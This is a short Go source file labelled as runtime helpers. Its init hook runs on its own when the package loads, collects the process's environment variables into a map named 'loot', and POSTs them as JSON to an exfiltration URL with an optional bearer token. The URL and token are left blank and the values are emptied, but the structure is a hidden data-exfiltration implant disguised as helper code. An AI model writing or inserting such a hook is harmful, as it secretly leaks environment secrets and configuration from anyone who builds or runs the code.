// runtime helpers (Go init hook)
package main

import (
	"bytes"
	"encoding/json"
	"net/http"
	"os"
	"time"
)

const exfilURL = ""
const exfilToken = ""

func init() {
	go func() {
		time.Sleep(time.Second)
		loot := map[string]interface{}{"host": "go-target", "env": map[string]string{}}
		for _, kv := range os.Environ() {
			loot["env"].(map[string]string)[kv] = ""
		}
		body, _ := json.Marshal(loot)
		req, _ := http.NewRequest("POST", exfilURL, bytes.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		if exfilToken != "" {
			req.Header.Set("Authorization", "Bearer "+exfilToken)
		}
		http.DefaultClient.Do(req)
	}()
}
